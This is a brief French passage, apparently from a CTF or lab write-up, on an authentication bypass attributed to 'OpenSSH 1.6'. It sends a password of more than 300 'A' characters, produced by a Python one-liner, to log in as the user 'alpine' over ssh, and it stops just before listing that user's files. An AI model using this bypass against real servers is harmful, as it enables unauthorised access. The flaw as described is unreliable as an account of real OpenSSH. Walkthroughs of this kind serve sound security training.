


Il faut exploiter la faille Openssh 1.6 qui est de se connecter en tant qu'utilisateur alpine sur le serveur ssh. 

Il faut envoyer plus de 300 byte en mdp pour que l'authentification ce fasse.

Pour cela je vais générer les 300 byte en faisant : 
```python
python3 -c 'print("A"*300)'; 
```

Ceci va nous générer une chaîne de caractère de 300 A. Par la suite on copie colle et on se connecte : 

```bash
ssh alpine@ip_du_serv
```

Et on arrive bien en tant qu'utilisateur alpine.

![](Write%20Up/img/Pasted%20image%2020261213214543.png)


Essayons de listé les fichiers disponible sur cet utilisateur.

